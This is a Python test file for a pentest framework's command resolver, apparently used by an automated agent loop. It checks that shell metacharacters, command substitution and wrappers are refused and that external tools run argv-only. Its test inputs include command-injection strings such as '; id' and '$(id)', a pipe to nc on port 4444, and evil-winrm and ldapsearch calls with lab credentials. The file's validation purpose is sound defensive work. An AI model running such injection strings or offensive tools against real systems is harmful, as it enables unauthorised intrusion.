"""Command-surface contract: LazyOwn cmd2 verb vs argv-only external shell."""

from __future__ import annotations

import sys

from modules.auto_registry import auto_verb_target
from modules.loop.command_surface import (
    resolve_command,
    resolve_for_step,
    resolve_tool_command,
    shell_argv,
)


def test_known_auto_command_infers_lazyown_and_external_binary_infers_shell():
    lazy = resolve_tool_command("apt_chain apt_ad_windows 10.0.0.5", "")
    assert lazy.ok and lazy.surface == "lazyown"
    external = resolve_tool_command("nmap -sV 10.0.0.5", "")
    assert external.ok and external.surface == "shell"
    assert external.argv == ("nmap", "-sV", "10.0.0.5")


def test_interactive_lazyown_commands_are_refused_with_guidance():
    for verb in ("getadusers 10.0.0.5", "evilwinrm pass", "psexec_py pass"):
        decision = resolve_tool_command(verb, "lazyown")
        assert not decision.ok
        assert "interactive" in decision.blocked
        assert "surface='shell'" in decision.blocked
    auto = resolve_tool_command("getadusers 10.0.0.5", "")
    assert not auto.ok and "interactive" in auto.blocked


def test_disabled_lazyown_verb_names_the_catalog_not_a_missing_binary():
    decision = resolve_tool_command("beacon_loop --client x", "lazyown")
    assert not decision.ok
    assert "not enabled" in decision.blocked
    assert "config/verbs.yaml" in decision.blocked


def test_unknown_verb_on_lazyown_surface_hints_shell():
    decision = resolve_tool_command("nmap -sV 10.0.0.5", "lazyown")
    assert not decision.ok
    assert "not one" in decision.blocked and "surface='shell'" in decision.blocked


def test_unknown_surface_is_refused():
    decision = resolve_tool_command("nmap 10.0.0.5", "powershell")
    assert not decision.ok
    assert "unknown surface" in decision.blocked


def test_shell_surface_refuses_metacharacters_substitution_and_wrappers():
    for command in (
        "nmap 10.0.0.5; id",
        "nmap 10.0.0.5 && id",
        "nmap 10.0.0.5 | nc 10.0.0.6 4444",
        "curl http://10.0.0.5 > /tmp/x",
        "echo $(id)",
        "echo `id`",
        "echo $HOME",
        "sh -c 'id'",
        "bash -c 'id'",
        "python3 -c 'print(1)'",
        "env FOO=1 nmap 10.0.0.5",
        "xargs nmap < hosts.txt",
        "find . -exec id \\;",
        "nmap 10.0.0.5\nid",
    ):
        argv, refusal = shell_argv(command)
        assert refusal, command
        assert argv == ()
    with_quotes = shell_argv(
        "ldapsearch -x -H ldap://10.0.0.5 -D 'Administrator@redlab.local' "
        "-w 'DomainAdminPassword' -b 'DC=redlab,DC=local' '(objectClass=*)' dn"
    )
    assert with_quotes[1] == ""
    assert with_quotes[0][0] == "ldapsearch"
    assert with_quotes[0][-2] == "(objectClass=*)"


def test_resolve_for_step_keeps_auto_legacy_empty():
    command, surface, refusal = resolve_for_step("nmap 10.0.0.5", "")
    assert command == "nmap 10.0.0.5"
    assert surface == "" and refusal == ""
    _command, resolved, refusal = resolve_for_step("getadusers 10.0.0.5", "lazyown")
    assert resolved == "" and "interactive" in refusal


def test_apt_chain_auto_target_override_uses_chain_target_not_chain_name():
    assert auto_verb_target("apt_chain apt_ad_windows 192.168.56.10") == "192.168.56.10"
    assert auto_verb_target("apt_chain apt_ad_windows") == ""


def test_execute_argv_streaming_runs_without_shell_expansion():
    from modules.auto_registry import execute_argv_streaming

    python = sys.executable
    output = execute_argv_streaming(
        [python, "-c", "import sys; print(sys.argv[1])", "$(id)"],
        timeout_sec=10,
    )
    assert "$(id)" in output
    assert "uid=" not in output


def test_build_executor_shell_surface_uses_argv_only(monkeypatch):
    import modules.auto_registry as registry
    from modules.lazy_runner import LoopRunConfig, build_executor

    seen: dict = {}

    def _fake_argv(argv, on_output=None, timeout_sec=0):
        seen["argv"] = list(argv)
        seen["timeout"] = timeout_sec
        return "ok"

    monkeypatch.setattr(registry, "execute_argv_streaming", _fake_argv)
    monkeypatch.setattr(registry, "execute_streaming", lambda *a, **k: pytest_fail("shell path used"))
    executor = build_executor(None, LoopRunConfig(verb_timeout=30.0), lambda _line: None, {"flag": False})
    assert executor.execute_surface("nmap -sV 10.0.0.5", "shell") == "ok"
    assert seen == {"argv": ["nmap", "-sV", "10.0.0.5"], "timeout": 30.0}


def pytest_fail(message: str) -> str:
    raise AssertionError(message)


def test_shell_argv_quotes_allow_literal_password_with_spaces():
    argv, refusal = shell_argv("evil-winrm -i 10.0.0.5 -u Administrator -p 'Pass Word' -c 'whoami'")
    assert refusal == ""
    assert argv == ("evil-winrm", "-i", "10.0.0.5", "-u", "Administrator", "-p", "Pass Word", "-c", "whoami")


def test_install_surface_accepts_only_allowlisted_recipes():
    allowed = resolve_command("sudo -n apt-get install -y socat", "install")
    assert allowed.ok and allowed.surface == "install"
    assert allowed.argv[:4] == ("sudo", "-n", "apt-get", "install")
    refused = resolve_command("sudo -n apt-get install -y socat; id", "install")
    assert not refused.ok
    arbitrary = resolve_command("sudo -n apt-get install -y evil-package", "install")
    assert not arbitrary.ok and "reserved" in arbitrary.blocked


def test_legacy_interactive_lazyown_wrappers_are_steered_to_shell():
    for command, expected in (
        ("ldapsearch -u Administrator -p pw -d redlab.local", "ignores passed flags"),
        ("cme smb 192.168.56.10 -u Administrator -p pw", "only accepts action words"),
        ("ad_ldap_enum 192.168.56.10", "interactive credential-file menu"),
    ):
        decision = resolve_tool_command(command, "lazyown")
        assert not decision.ok
        assert expected in decision.blocked
